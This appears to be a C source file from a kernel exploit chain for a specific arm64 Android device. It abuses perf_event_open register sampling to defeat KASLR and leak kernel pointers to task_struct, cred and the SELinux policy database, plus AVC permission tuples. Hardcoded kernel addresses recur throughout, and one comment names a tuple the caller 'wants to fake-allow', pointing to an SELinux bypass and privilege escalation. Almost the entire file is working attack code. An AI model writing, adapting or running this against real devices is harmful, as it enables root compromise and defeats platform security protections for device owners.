/* RO-only slide (match2.py-style): sample kernel text PCs via perf_event_open,
 * compute KASLR slide as sampled_page - static_page. No kernel write, no waiter.
 * Sourced from PD2156 perf_slide_run shape; constants from Y75 target.h only. */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>
#include "offset.h"

static int perf_open(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 100;
  pe.sample_type = PERF_SAMPLE_IP;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_kernel = 0;
  pe.exclude_hv = 1;
  pe.wakeup_events = 1;
  return (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
}

/* Read-only probe: sample interrupted kernel registers with
 * PERF_SAMPLE_REGS_INTR and report heavy-hitter values per register.
 * Used to validate a task_struct leak; performs no kernel writes. */
int y75_perf_reg_probe(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 1000;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL; /* regs 1..31; reg 0 is rejected by perf_reg_validate */
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("regprobe: perf_event_open failed errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 257;  /* large ring: keep the whole workload */
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("regprobe: mmap failed errno=%d\n", errno); close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (int i = 0; i < 200000; i++) syscall(__NR_getpid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = 0;
  /* Lossy top-k per register (k=4): candidates that survive are heavy hitters. */
  uint64_t cand[32][4]; int cnt[32][4]; int used[32];
  memset(cand, 0, sizeof(cand)); memset(cnt, 0, sizeof(cnt)); memset(used, 0, sizeof(used));
  int samples = 0;
  while (tail < head && samples < 20000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
    if (!h->size) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      pp += 8;                       /* IP */
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        for (int r = 1; r <= 31; r++) {
          uint64_t v = *(uint64_t *)pp; pp += 8;
          if (v < 0xffffff8000000000ULL) continue;
          int slot = -1;
          for (int j = 0; j < used[r]; j++) if (cand[r][j] == v) { slot = j; break; }
          if (slot >= 0) { cnt[r][slot]++; continue; }
          if (used[r] < 4) { cand[r][used[r]] = v; cnt[r][used[r]] = 1; used[r]++; continue; }
          for (int j = 0; j < 4; j++) if (--cnt[r][j] == 0) { cand[r][j] = 0; }
          int keep = 0;
          for (int j = 0; j < 4; j++) if (cand[r][j]) { cand[r][keep] = cand[r][j]; cnt[r][keep] = cnt[r][j]; keep++; }
          used[r] = keep;
        }
        samples++;
      }
    }
    tail += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  printf("regprobe: samples=%d\n", samples);
  for (int r = 1; r <= 31; r++) {
    for (int j = 0; j < used[r]; j++) {
      if (cnt[r][j] >= 5)
        printf("regprobe: reg%d top=%016llx votes=%d\n", r,
               (unsigned long long)cand[r][j], cnt[r][j]);
    }
  }
  return 0;
}

#ifndef Y75_RO
/* Full build only: the workload uses the write-stage helper. */
#include <sched.h>
#include <sys/wait.h>
#include <dirent.h>
#include <fcntl.h>
#include <stdlib.h>
int y75_perf_slide(uint64_t *out_slide);
long sched_setattr_tid(int tid, int nice_value);

static void tp_tally(uint64_t *vals, int *cnts, int *n, uint64_t v, int cap) {
  for (int i = 0; i < *n; i++) if (vals[i] == v) { cnts[i]++; return; }
  if (*n < cap) { vals[*n] = v; cnts[*n] = 1; (*n)++; }
}

/* Read-only task leak probe: sample registers only while the interrupted IP
 * is inside __sched_setscheduler (x19 = task) or __schedule (x20 = task).
 * Function ranges from vmlinux_389.elf (nm -n). No kernel writes. */
uintptr_t y75_perf_task_leak(void) {
  uint64_t slide = 0;
  if (y75_perf_slide(&slide) != 0) { printf("taskprobe: slide failed\n"); return -1; }
  const uint64_t ss_start = 0xffffff80080fc400ULL + slide;
  const uint64_t ss_end   = 0xffffff80080fd2d8ULL + slide;
  const uint64_t sc_start = 0xffffff8009278c90ULL + slide;
  const uint64_t sc_end   = 0xffffff8009279e24ULL + slide;
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 500;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("taskprobe: perf_event_open errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 257;  /* large ring: keep the whole workload */
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("taskprobe: mmap errno=%d\n", errno); close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  int tid = (int)syscall(__NR_gettid);
  for (int i = 0; i < 60000; i++) {
    sched_setattr_tid(tid, 0);
    if ((i & 7) == 0) sched_yield();
  }
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = 0;
  uint64_t v19[32]; int c19[32]; int n19 = 0;
  uint64_t v20[32]; int c20[32]; int n20 = 0;
  int samples = 0, ss_hits = 0, sc_hits = 0;
  while (tail < head && samples < 20000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
    if (!h->size) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp; pp += 8;
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        for (int r = 1; r <= 31; r++) {
          uint64_t v = *(uint64_t *)pp; pp += 8;
          if (ip >= ss_start && ip < ss_end && r == 19) { tp_tally(v19, c19, &n19, v, 32); ss_hits++; }
          if (ip >= sc_start && ip < sc_end && r == 20) { tp_tally(v20, c20, &n20, v, 32); sc_hits++; }
        }
        samples++;
      }
    }
    tail += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  printf("taskprobe: slide=%016llx samples=%d ss_hits=%d sc_hits=%d\n",
         (unsigned long long)slide, samples, ss_hits, sc_hits);
  for (int i = 0; i < n19; i++)
    if (c19[i] >= 2) printf("taskprobe: x19@__sched_setscheduler %016llx votes=%d\n",
                           (unsigned long long)v19[i], c19[i]);
  for (int i = 0; i < n20; i++)
    if (c20[i] >= 2) printf("taskprobe: x20@__schedule %016llx votes=%d\n",
                           (unsigned long long)v20[i], c20[i]);
  uintptr_t best = 0;
  int bestv = 0;
  for (int i = 0; i < n19; i++)
    if (c19[i] > bestv) { bestv = c19[i]; best = (uintptr_t)v19[i]; }
  printf("taskprobe: task=%016llx votes=%d\n",
         (unsigned long long)best, bestv);
  return bestv >= 5 ? best : 0;
}

int y75_perf_task_probe(void) {
  (void)y75_perf_task_leak();
  return 0;
}

/* Read-only cred leak probe: sample x21 only in the prepare_creds window where
 * x21 = current->cred (mrs sp_el0; ldr [sp_el0+0x640]). Workload: fork loop. */
/* Read-only policydb leak: sample x28 only at the permissive_map check in
 * security_compute_av (0x84aebe4: add x0,x28,#0x1d0). Workload: open many
 * distinct inodes so AVC misses call security_compute_av. */
uintptr_t y75_perf_pdb_leak(void) {
  uint64_t slide = 0;
  if (y75_perf_slide(&slide) != 0) { printf("pdprobe: slide failed\n"); return 0; }
  const uint64_t pd_start = 0xffffff80084aeb5cULL + slide;
  const uint64_t pd_end   = 0xffffff80084af49cULL + slide;
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 200;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("pdprobe: perf_event_open errno=%d\n", errno); return 0; }
  size_t pg = 4096, map_sz = pg * 257;
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("pdprobe: mmap errno=%d\n", errno); close(fd); return 0; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  {
    static const char *dirs[] = {
      "/system/bin", "/system/framework", "/system/lib64", "/vendor/bin",
    };
    static char names[512][96];
    int nn = 0;
    for (size_t di = 0; di < sizeof(dirs)/sizeof(dirs[0]) && nn < 512; di++) {
      DIR *d = opendir(dirs[di]);
      if (!d) continue;
      struct dirent *de;
      while ((de = readdir(d)) && nn < 512) {
        if (de->d_name[0] == '.') continue;
        snprintf(names[nn], sizeof(names[nn]), "%s/%s", dirs[di], de->d_name);
        nn++;
      }
      closedir(d);
    }
    for (int round = 0; round < 8; round++)
      for (int i = 0; i < nn; i++) { int f = open(names[i], O_RDONLY); if (f >= 0) close(f); }
    /* every process has a different SID -> unique (ssid,tsid,class) checks */
    for (int round = 0; round < 3; round++) {
      DIR *pd = opendir("/proc");
      if (!pd) break;
      struct dirent *de;
      while ((de = readdir(pd))) {
        int pid = atoi(de->d_name);
        if (pid <= 1) continue;
        static const char *subs[] = { "status", "cmdline", "attr/current", "stat" };
        for (size_t k = 0; k < sizeof(subs)/sizeof(subs[0]); k++) {
          char path[64];
          snprintf(path, sizeof(path), "/proc/%d/%s", pid, subs[k]);
          int f = open(path, O_RDONLY); if (f >= 0) close(f);
        }
      }
      closedir(pd);
    }
  }
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = (head > dsz) ? head - dsz : 0;
  size_t scanned = 0;
  uint64_t vals[32]; int cnts[32]; int nv = 0;
  int samples = 0, hits = 0;
  while (tail < head && scanned < dsz && samples < 40000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
    if (h->type != PERF_RECORD_SAMPLE || h->size != 272) {
      tail += 8; scanned += 8; continue;
    }
    {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp; pp += 8;
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        for (int r = 1; r <= 31; r++) {
          uint64_t v = *(uint64_t *)pp; pp += 8;
          if (r == 28 && ip >= pd_start && ip < pd_end) { tp_tally(vals, cnts, &nv, v, 32); hits++; }
        }
        samples++;
      }
    }
    tail += h->size;
    scanned += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  uintptr_t best = 0; int bestv = 0;
  for (int i = 0; i < nv; i++) if (cnts[i] > bestv) { bestv = cnts[i]; best = (uintptr_t)vals[i]; }
  printf("pdprobe: slide=%016llx samples=%d hits=%d policydb=%016llx votes=%d\n",
         (unsigned long long)slide, samples, hits,
         (unsigned long long)best, bestv);
  return bestv >= 5 ? best : 0;
}

int y75_perf_pdb_probe(void) { (void)y75_perf_pdb_leak(); return 0; }

/* Read-only AVC tuple leak: at avc_lookup+0x58.. (0xffffff8008495cd4) w21/w20/w19
 * hold (ssid, tsid, tclass) per the movs at 0x5cc4..0x5ccc. Two workloads:
 * phase 0 setuid(0) exercises the CAP_SETUID capability check (reaches
 * selinux_capable only if cap_capable passes; with bit 7 in cap_effective it
 * does, and the SELinux denial returns EPERM so nothing changes), phase 1
 * open() always reaches avc_has_perm. No kernel write. */
#define AVC_TUPLE_MAX 16
struct avc_tuple { uint32_t ssid, tsid, tclass; int votes; };

static void avc_tuple_tally(struct avc_tuple *t, int *nt, uint32_t s,
                            uint32_t t2, uint32_t c, int max) {
  for (int i = 0; i < *nt; i++) {
    if (t[i].ssid == s && t[i].tsid == t2 && t[i].tclass == c) { t[i].votes++; return; }
  }
  if (*nt < max) { t[*nt].ssid = s; t[*nt].tsid = t2; t[*nt].tclass = c; t[*nt].votes = 1; (*nt)++; }
}

static void avc_tuple_dump(const char *tag, struct avc_tuple *t, int nt, int hits, int samples) {
  printf("avcleak: %s samples=%d hits=%d tuples=%d\n", tag, samples, hits, nt);
  for (int i = 0; i < nt; i++)
    printf("avcleak: %s tuple ssid=%u tsid=%u tclass=%u votes=%d\n",
           tag, t[i].ssid, t[i].tsid, t[i].tclass, t[i].votes);
}

int y75_perf_avc_leak(uint32_t *out_ssid, uint32_t *out_tsid,
                      uint32_t *out_tclass, int *out_votes) {
  uint64_t slide = 0;
  if (y75_perf_slide(&slide) != 0) { printf("avcleak: slide failed\n"); return -1; }
  const uint64_t av_start = 0xffffff8008495cd4ULL + slide;
  const uint64_t av_end   = 0xffffff8008495d4cULL + slide;
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 100;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("avcleak: perf_event_open errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 257;
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("avcleak: mmap errno=%d\n", errno); close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;

  struct avc_tuple top[AVC_TUPLE_MAX];
  int nt = 0, samples = 0, hits = 0;
  uint64_t scanned[2] = {0, 0};
  int hcnt[2] = {0, 0};
  int nts[2] = {0, 0};
  struct avc_tuple tups[2][AVC_TUPLE_MAX];
  size_t dstart = 0;

  for (int phase = 0; phase < 2; phase++) {
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    if (phase == 0) {
      for (int i = 0; i < 1200000; i++)
        syscall(SYS_setuid, 0);
    } else {
      static const char *paths[] = {
        "/system/bin/sh", "/system/bin/toybox", "/system/framework/framework.jar",
        "/system/lib64/libc.so", "/vendor/build.prop", "/proc/version",
      };
      for (int i = 0; i < 150000; i++) {
        for (size_t k = 0; k < sizeof(paths)/sizeof(paths[0]); k++) {
          int f = open(paths[k], O_RDONLY);
          if (f >= 0) close(f);
        }
      }
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = (dstart > dsz) ? dstart - dsz : 0;
    size_t scan = 0;
    while (tail < head && scan < dsz) {
      struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
      if (h->type != PERF_RECORD_SAMPLE || h->size != 272) {
        tail += 8; scan += 8; continue;
      }
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp; pp += 8;
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        uint64_t regs[32];
        for (int r = 1; r <= 31; r++) { regs[r] = *(uint64_t *)pp; pp += 8; }
        if (ip >= av_start && ip < av_end) {
          uint32_t s = (uint32_t)regs[21], t2 = (uint32_t)regs[20], c = (uint32_t)regs[19] & 0xffff;
          avc_tuple_tally(tups[phase], &nts[phase], s, t2, c, AVC_TUPLE_MAX);
          hcnt[phase]++;
          avc_tuple_tally(top, &nt, s, t2, c, AVC_TUPLE_MAX);
        }
        samples++;
      }
      tail += h->size; scan += h->size;
    }
    scanned[phase] = scan;
    dstart = head;
    meta->data_tail = head;
    hits = 0;
    for (int i = 0; i < AVC_TUPLE_MAX; i++) hits += 0;
    avc_tuple_dump(phase == 0 ? "setuid" : "open", tups[phase], nts[phase], hcnt[phase], samples);
    samples = 0;
  }
  (void)scanned; (void)hits;
  /* Prefer the phase-0 (setuid / capability) tuple: that is the one the caller
   * wants to fake-allow. Fall back to phase 1 if phase 0 saw nothing. */
  int bi = -1, bv = -1, bph = 0;
  for (int ph = 0; ph < 2; ph++) {
    for (int i = 0; i < nts[ph]; i++) {
      if (tups[ph][i].votes > bv) { bv = tups[ph][i].votes; bi = i; bph = ph; }
    }
    if (bv >= 0) break;
  }
  struct avc_tuple best = {0, 0, 0, 0};
  if (bi >= 0) best = tups[bph][bi];
  if (out_ssid) *out_ssid = best.ssid;
  if (out_tsid) *out_tsid = best.tsid;
  if (out_tclass) *out_tclass = best.tclass;
  if (out_votes) *out_votes = best.votes;
  printf("avcleak: best phase=%s ssid=%u tsid=%u tclass=%u votes=%d\n",
         bph == 0 ? "setuid" : "open", best.ssid, best.tsid, best.tclass, best.votes);
  munmap(map, map_sz);
  close(fd);
  return bi >= 0 ? 0 : -1;
}

int y75_perf_avc_probe(void) {
  uint32_t s = 0, t = 0, c = 0; int v = 0;
  (void)y75_perf_avc_leak(&s, &t, &c, &v);
  return 0;
}

uintptr_t y75_perf_cred_leak(void) {
  uint64_t slide = 0;
  if (y75_perf_slide(&slide) != 0) { printf("credprobe: slide failed\n"); return 0; }
  const uint64_t pr_start = 0xffffff80080e5df8ULL + slide;
  const uint64_t pr_end   = 0xffffff80080e5f50ULL + slide;  /* x21 = cred until the epilogue */
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 500;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("credprobe: perf_event_open errno=%d\n", errno); return 0; }
  size_t pg = 4096, map_sz = pg * 257;  /* large ring: keep the whole workload */
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("credprobe: mmap errno=%d\n", errno); close(fd); return 0; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (int i = 0; i < 6000; i++) {
    pid_t c = fork();
    if (c == 0) _exit(0);
    if (c > 0) { int st; waitpid(c, &st, 0); }
  }
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = (head > dsz) ? head - dsz : 0;  /* ring wrapped: parse last window */
  size_t scanned = 0;
  uint64_t vals[32]; int cnts[32]; int nv = 0;
  int samples = 0, hits = 0;
  while (tail < head && scanned < dsz && samples < 40000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
    if (h->type != PERF_RECORD_SAMPLE || h->size != 272) {
      tail += 8; scanned += 8; continue;  /* resync after a lost boundary */
    }
    {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp; pp += 8;
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        for (int r = 1; r <= 31; r++) {
          uint64_t v = *(uint64_t *)pp; pp += 8;
          if (r == 21 && ip >= pr_start && ip < pr_end) {
            tp_tally(vals, cnts, &nv, v, 32);
            hits++;
          }
        }
        samples++;
      }
    }
    tail += h->size;
    scanned += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  uintptr_t best = 0;
  int bestv = 0;
  for (int i = 0; i < nv; i++)
    if (cnts[i] > bestv) { bestv = cnts[i]; best = (uintptr_t)vals[i]; }
  printf("credprobe: slide=%016llx samples=%d hits=%d cred=%016llx votes=%d\n",
         (unsigned long long)slide, samples, hits,
         (unsigned long long)best, bestv);
  return bestv >= 5 ? best : 0;
}

int y75_perf_cred_probe(void) {
  (void)y75_perf_cred_leak();
  return 0;
}

/* Read-only type probe: sample x1 (the bit argument) at ebitmap_get_bit during
 * an AVC-miss workload. That is the type index permissive_map is queried with.
 * No kernel writes. */
int y75_perf_type_probe(void) {
  uint64_t slide = 0;
  if (y75_perf_slide(&slide) != 0) { printf("typeprobe: slide failed\n"); return -1; }
  const uint64_t eb_start = 0xffffff80084a5f1cULL + slide;
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 200;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xfffffffeULL;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { printf("typeprobe: perf_event_open errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 257;
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { printf("typeprobe: mmap errno=%d\n", errno); close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t dsz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  {
    static const char *dirs[] = { "/proc", "/dev/__properties__", "/system/bin" };
    for (size_t di = 0; di < sizeof(dirs)/sizeof(dirs[0]); di++) {
      DIR *d = opendir(dirs[di]);
      if (!d) continue;
      struct dirent *de;
      while ((de = readdir(d))) {
        if (de->d_name[0] == '.') continue;
        char path[160];
        snprintf(path, sizeof(path), "%s/%s", dirs[di], de->d_name);
        int f = open(path, O_RDONLY); if (f >= 0) close(f);
      }
      closedir(d);
    }
  }
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = 0;
  uint64_t vals[64]; int cnts[64]; int nv = 0;
  int samples = 0, hits = 0;
  while (tail < head && samples < 20000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % dsz));
    if (!h->size) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp; pp += 8;
      uint64_t abi = *(uint64_t *)pp; pp += 8;
      if (abi == 1 || abi == 2) {
        uint64_t rv1 = 0, rv8 = 0;
        for (int r = 1; r <= 31; r++) {
          uint64_t v = *(uint64_t *)pp; pp += 8;
          if (r == 1) rv1 = v;
          if (r == 8) rv8 = v;
        }
        /* First 3 instructions only: x8 = ebitmap.highbit, x1 = bit. Pack
         * (highbit, bit); the permissive_map call has our unique huge highbit. */
        if (ip >= eb_start && ip < eb_start + 0xc) {
          tp_tally(vals, cnts, &nv,
                   (rv8 << 32) | (rv1 & 0xffffffffULL), 64);
          hits++;
        }
        samples++;
      }
    }
    tail += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  printf("typeprobe: slide=%016llx samples=%d eb_hits=%d\n",
         (unsigned long long)slide, samples, hits);
  uint64_t best = 0; int bestv = 0;
  for (int i = 0; i < nv; i++) {
    printf("typeprobe: highbit %08llx x1 %08llx votes=%d\n",
           (unsigned long long)(vals[i] >> 32),
           (unsigned long long)(vals[i] & 0xffffffffULL), cnts[i]);
    if (cnts[i] > bestv) { bestv = cnts[i]; best = vals[i]; }
  }
  printf("typeprobe: best highbit %08llx type %08llx votes=%d\n",
         (unsigned long long)(best >> 32),
         (unsigned long long)(best & 0xffffffffULL), bestv);
  return bestv >= 5 ? (int)(best & 0xffffffffULL) : -1;
}
#endif /* !Y75_RO */

int y75_perf_slide(uint64_t *out_slide) {
  int fd = perf_open();
  if (fd < 0) { printf("perf_event_open failed errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 9;
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t data_sz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (int i = 0; i < 300000; i++) syscall(__NR_getpid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  static struct { uint64_t s; int v; } votes[128];
  int nv = 0, samples = 0, kern = 0, candpass = 0;
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = 0;
  while (tail < head && samples < 20000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % data_sz));
    if (h->size == 0) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp;
      samples++;
      if (ip >= 0xffffff8000000000ULL) {
        kern++;
        uint64_t ipage = ip & ~0x1fffffULL;
        /* Y75: only entry-page candidate derived from ELF (sys_getpid is same 2MB page). */
        uint64_t sl = ipage - ((KIMAGE_TEXT_BASE + PERF_STATIC_ENTRY_PAGE) & ~0x1fffffULL);
        if (sl == 0 || sl > 0x4000000000ULL || (sl & 0x1fffffULL) != 0) { tail += h->size; continue; }
        candpass++;
        int found = -1;
        for (int j = 0; j < nv; j++) if (votes[j].s == sl) { found = j; break; }
        if (found < 0 && nv < 128) { votes[nv].s = sl; votes[nv].v = 1; nv++; }
        else if (found >= 0) votes[found].v++;
      }
    }
    tail += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  printf("perf slide diag: samples=%d kern=%d candpass=%d nv=%d\n", samples, kern, candpass, nv);
  int best = -1;
  for (int j = 0; j < nv; j++) if (best < 0 || votes[j].v > votes[best].v) best = j;
  if (best < 0) { printf("perf slide: no candidates (samples=%d)\n", samples); return -1; }
  printf("perf slide: best_votes=%d/%d slide=0x%llx\n", votes[best].v, samples, (unsigned long long)votes[best].s);
  if (votes[best].v < 5) { printf("perf slide: weak vote\n"); return -1; }
  *out_slide = votes[best].s;
  return 0;
}
